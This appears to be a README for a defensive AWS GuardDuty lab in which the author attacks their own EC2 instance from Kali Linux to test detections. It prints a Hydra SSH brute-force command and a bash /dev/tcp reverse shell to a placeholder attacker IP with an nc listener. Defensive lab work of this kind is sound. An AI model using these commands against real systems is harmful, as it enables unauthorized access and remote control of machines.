<h1>🛡️ Cloud Detection and Response with AWS GuardDuty Runtime Monitoring</h1>

<h2>Description</h2>

This project demonstrates how to design, deploy, attack, and monitor a cloud environment using **AWS GuardDuty**, **Runtime Monitoring**, and **Malware Protection**.  
I built an isolated AWS environment centered around an Amazon Linux 2 EC2 instance and simulated multiple real-world attack techniques from a Kali Linux machine to analyze how GuardDuty detects malicious activity.

The focus was on understanding:

- How GuardDuty correlates network, DNS, CloudTrail, and runtime events  
- How the GuardDuty Runtime Agent enhances detection visibility  
- How misconfigurations (VPC endpoints, SG rules, IAM permissions) affect coverage  
- How GuardDuty classifies reconnaissance, brute-force, backdoor behavior, and malware  

<br>

---

<h2>Cloud Services, Tools, and Utilities Used</h2>

### **AWS Services**
- **Amazon GuardDuty**  
  - Foundational data sources  
  - EC2 Runtime Monitoring  
  - Malware Protection  
  - Threat Intelligence + DNS anomaly detection  
- **Amazon EC2**  
- **IAM Roles & Policies**  
- **VPC (Subnet, IGW, Route Tables)**  
- **Interface VPC Endpoints (PrivateLink)**  

---

### **Security Tools**

- **Kali Linux** - Attack Machine
- **Nmap** – Recon & port scanning  
- **Hydra** – SSH brute-force simulation  
- **Netcat** – Reverse shell listener  
- **EICAR** – Malware simulation  


<br>

---

<h2>Program Walk-through:</h2>

Below is a structured breakdown of each phase of the project.

---

<h1>Phase 1: AWS Environment & VPC Setup</h1>

I created a dedicated VPC with:

- A **public subnet**  
- An attached **Internet Gateway**  
- Proper routing to support outbound traffic  
- A monitored **Amazon Linux 2 EC2 instance** with:
  - Public IPv4 address  
  - SSH & HTTPS open for the lab  
  - IAM role for SSM + GuardDuty runtime  

<img width="1903" height="443" alt="Screenshot 2025-11-19 161845" src="https://github.com/user-attachments/assets/fe681dea-f96e-4dab-a61d-70b791c1dfeb" />
<img width="1654" height="386" alt="Screenshot 2025-11-19 162808" src="https://github.com/user-attachments/assets/0120c991-e1c0-4704-abd9-9408cb7f245c" />
<img width="1792" height="517" alt="Screenshot 2025-11-19 164302" src="https://github.com/user-attachments/assets/5f4d6a82-930e-47c6-b1ec-274726278e94" />
<img width="1247" height="236" alt="Screenshot 2025-11-20 131436" src="https://github.com/user-attachments/assets/b94e418f-d65a-4ae3-853e-32a6906cff38" />
<img width="1513" height="784" alt="Screenshot 2025-11-20 141223" src="https://github.com/user-attachments/assets/e65f1ae5-3490-47bb-90f8-06909def3f8a" />
<img width="1906" height="715" alt="Screenshot 2025-11-24 095809" src="https://github.com/user-attachments/assets/381ed07a-1bc3-4f53-9fa8-a3b8d164c52f" />
<img width="1882" height="757" alt="Screenshot 2025-11-24 095758" src="https://github.com/user-attachments/assets/8a8df6f1-48fc-49bd-a535-c3b6d7b6da45" />
<img width="1749" height="554" alt="Screenshot 2025-11-20 155809" src="https://github.com/user-attachments/assets/5987ffbc-d97b-4b96-a9e2-a8e9927583b1" />



<br>

---

<h1>Phase 2: Enabling GuardDuty & Runtime Monitoring</h1>

I enabled all GuardDuty features:

- CloudTrail monitoring  
- VPC Flow Logs  
- DNS Logs  
- **Runtime Monitoring** (EC2)  
- **Malware Protection**  

Runtime monitoring required the GuardDuty unified agent to be installed on the EC2 instance, which I validated using system logs and GuardDuty’s coverage panel.

<img width="1914" height="955" alt="Screenshot 2025-11-20 173631" src="https://github.com/user-attachments/assets/5f377fd3-5ce5-49e7-b7df-4f95625e0138" />

<br>

---

<h1>Phase 3: Fixing GuardDuty Runtime Monitoring (VPC Endpoint Issue)</h1>

GuardDuty initially showed my EC2 instance as **Unhealthy** for runtime monitoring.

After investigating logs and AWS documentation, I discovered the root cause:

### ❌ Missing GuardDuty Data-Plane VPC Endpoint  
Runtime telemetry couldn't reach GuardDuty without the correct PrivateLink endpoint.

### ✔ Fix implemented

1. Created the correct **Interface VPC Endpoint** for GuardDuty in the same **AZ** as my EC2 instance  
2. Attached a Security Group allowing HTTPS (443) from the EC2 SG  
3. Restarted the GuardDuty runtime agent  
4. Confirmed **1/1 healthy EC2 instances** in the GuardDuty Coverage panel  

<img width="1584" height="622" alt="Screenshot 2025-11-20 144558" src="https://github.com/user-attachments/assets/1900cd43-1230-4cab-903f-4ee3fbd5dfd8" />
<img width="1849" height="809" alt="Screenshot 2025-11-20 151929" src="https://github.com/user-attachments/assets/d4829f92-8e41-4be9-9876-f0e28d8340e9" />
<img width="1849" height="809" alt="Screenshot 2025-11-20 151929" src="https://github.com/user-attachments/assets/e08eeca5-3a6d-4188-8b83-24f173804b93" />
<img width="1145" height="319" alt="Screenshot 2025-11-20 154725" src="https://github.com/user-attachments/assets/f3f97b1a-6bcd-443a-806b-f4e6df2c0474" />
<img width="1809" height="827" alt="Screenshot 2025-11-20 153705" src="https://github.com/user-attachments/assets/960a0a25-d197-46a6-b25b-5f4db1bbef09" />
<img width="1414" height="480" alt="Screenshot 2025-11-20 161954" src="https://github.com/user-attachments/assets/1fda3c10-332d-4df2-bd03-50b7901e5ef4" />

<br>

---

<h1>Phase 4: Attack Simulations from Kali Linux</h1>

Once the environment was fully monitored, I launched several attacks from a Kali Linux machine to observe GuardDuty’s detection capabilities.

<br>

<h2> Attack 1 — Nmap Reconnaissance</h2>

Performed a full-port Nmap scan:

- Host discovery  
- Service detection  
- Version probing  

Expected detection:  
**Recon:EC2/Portscan**


<img width="1081" height="480" alt="Screenshot 2025-11-20 164245" src="https://github.com/user-attachments/assets/085545d9-de83-42bb-8f49-b1ef5460e532" />

<br>


<h2> Attack 2 — Hydra SSH Brute Force</h2>

Using Hydra and a password list:
hydra -l ec2-user -P rockyou.txt ssh://<EC2_PUBLIC_IP>

Expected detection:  
**UnauthorizedAccess:EC2/SSHBruteForce**

<img width="738" height="696" alt="Screenshot 2025-11-20 170804" src="https://github.com/user-attachments/assets/2d73b20f-55c2-4ebb-9f1e-dafe1f971274" />

<br>

<h2> Attack 3 — Reverse Shell from EC2 → Kali</h2>

On Kali:

nc -lvnp 4444

On the EC2 instance:

```bash
bash -i >& /dev/tcp/<KALI_PUBLIC_IP>/4444 0>&1
```

Expected detection:

Execution:Runtime/ReverseShell

Behavior:EC2/NetworkBackdoor


<img width="1632" height="777" alt="Screenshot 2025-11-21 184612" src="https://github.com/user-attachments/assets/bc929b58-4fff-48ac-891c-24680a6d0864" />

<br> <h2> Attack 4 — Malware Simulation (EICAR Test File)</h2>

I downloaded the harmless EICAR test file to simulate malware behavior.

Expected detection:

Trojan:EC2/MaliciousFile

Malware:Behavior/Execution

<h1>Phase 5: GuardDuty Findings & Analysis</h1>

GuardDuty successfully captured multiple attack stages:

Findings included:

Recon:EC2/Portscan

Execution:Runtime/ReverseShell

Trojan:EC2/MaliciousFile

GuardDuty provided detailed contextual information including:

Affected instance metadata

Process-level events

Network events

Attack source IP

Threat intelligence matches

<img width="1669" height="823" alt="Screenshot 2025-11-21 184636" src="https://github.com/user-attachments/assets/a1057402-54ac-4108-aed6-b9ed3be9fc25" />
<img width="1623" height="786" alt="Screenshot 2025-11-21 184702" src="https://github.com/user-attachments/assets/213eaad2-6c11-4289-bd69-0aca798ddd92" />
<img width="1219" height="799" alt="Screenshot 2025-11-21 184844" src="https://github.com/user-attachments/assets/6986b011-7c89-4b71-9638-69341029e632" />
<img width="800" height="749" alt="Screenshot 2025-11-21 184855" src="https://github.com/user-attachments/assets/73a75893-cb94-4785-870f-95ff983315ee" />
<img width="1207" height="855" alt="Screenshot 2025-11-21 083259" src="https://github.com/user-attachments/assets/57128ffd-5dd9-4185-b3b7-79bff755f71e" />

<br>
<h2>Lessons Learned</h2>

Runtime Monitoring provides deep behavioral insight
It surfaces process-level actions like reverse shells that VPC logs alone cannot detect.

GuardDuty is sensitive to network misconfigurations
Without the correct PrivateLink endpoint, runtime monitoring cannot function.

Cloud security relies heavily on correct IAM + SG rules
Every successful detection depended on correct scoping and permissions.

EICAR is a safe and powerful way to test malware detection

GuardDuty findings tell a clear “attack story”
From recon → brute-force → compromise → C2 behavior.

<br>
<h2>Future Improvements</h2>

If expanding the project, I would:

Integrate GuardDuty → AWS Security Hub

Use AWS Detective for deeper investigation

Build automated responses (quarantine instance, SG updates)

Add EKS cluster for Kubernetes Runtime Monitoring

Forward GuardDuty findings to Splunk or ELK for SIEM correlation

<br>
<h2>Conclusion</h2>

This project provided experience building, attacking, and monitoring a cloud environment using AWS GuardDuty.
Through simulated adversarial activity — from port scans to reverse shells — I validated how GuardDuty captures, classifies, and prioritizes threats.

This lab significantly strengthened my understanding of:

Cloud workload protection

AWS threat detection architecture

Runtime-level behavioral analysis

Cloud attack techniques and defense strategies
